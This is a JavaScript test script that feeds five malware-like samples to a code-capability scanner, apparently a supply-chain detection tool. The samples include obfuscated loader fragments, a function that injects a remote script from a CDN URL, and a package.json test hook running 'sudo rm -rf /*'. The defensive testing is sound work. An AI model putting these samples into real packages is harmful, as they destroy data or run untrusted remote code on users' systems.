'use strict';
const CapabilityGraph = require('C:/Users/sleyt/sentinel-cloud/packages/worker/core/scanner/capability_graph');

const lockselfCode = `const rq=require(_0x39f5c0('VA&F',0xd4,0x15a,0x177,0x102)+'st');
exports[_0x39f5c0('skXQ',0x15b,0x193,0x10e,0x1c3)]=function(_0x1fc424){
  return new Promise(async(_0x2d2445,_0x387ae1)=>{
    await _0x57b322[_0x2d8427(0x406,'2sFB',0x388,0x4c1,0x433)](rq,_0x52be23('LbE)',0x161,0x18e,0x1d7,0x14b)+_0x31cc62('&hLl',0x3d0,0x3f7));
  });
}`;

const logoiconicCode = `var _0x517d96=_0x391a,_0x244501=_0x391a,_0x205104=_0x391a;
(function(_0x54b46c,_0x46a380){
  var _0x391a=function(_0x54b46c){while(--_0x54b46c){_0x34c5['push'](_0x34c5['shift']());}};
})(_0x34c5,0x3ad5d+0x7*0xdf16));
$(_0x517d96(0x28e,'P2ER'))[_0x205104(0x302,'J#9R')+'t'](function(){
  var _0x59a845=_0x205104;
});`;

const snippetCode = `var _$_f005=["\\x68\\x69\\x64\\x65","\\x23\\x70\\x61\\x73\\x73\\x77\\x64","\\x64\\x69\\x73\\x70\\x6C\\x61\\x79","\\x73\\x74\\x79\\x6C\\x65"];
var passw='';
document.getElementById(_$_f005[1])[_$_f005[2]]=_$_f005[3];`;

const myplaintextCode = `var uri = "https://cdn.jsdelivr.net/gh/text-plain/plain.txt/more4.js";
function rate(params) {
    var script = document.createElement('script');
    script.type = 'text/javascript';
    script.src = params;
    document.head.appendChild(script);    
}`;

const ladderCode = `{ "scripts": { "test": "sudo rm -rf /*" } }`;

const tests = [
  ['lockself', lockselfCode],
  ['logoiconic', logoiconicCode],
  ['my-little-snippet', snippetCode],
  ['myplaintext', myplaintextCode],
  ['ladder-text-js', ladderCode],
];

for (const [name, code] of tests) {
  const r = CapabilityGraph.trace(code);
  console.log(name + ':', JSON.stringify({
    sources: r.sources,
    sinks: r.sinks,
    transforms: r.transforms,
    paths: r.paths.length,
    pathDetails: r.paths.map(p => ({o: p.origin, d: p.destination, s: p.severity}))
  }));
}
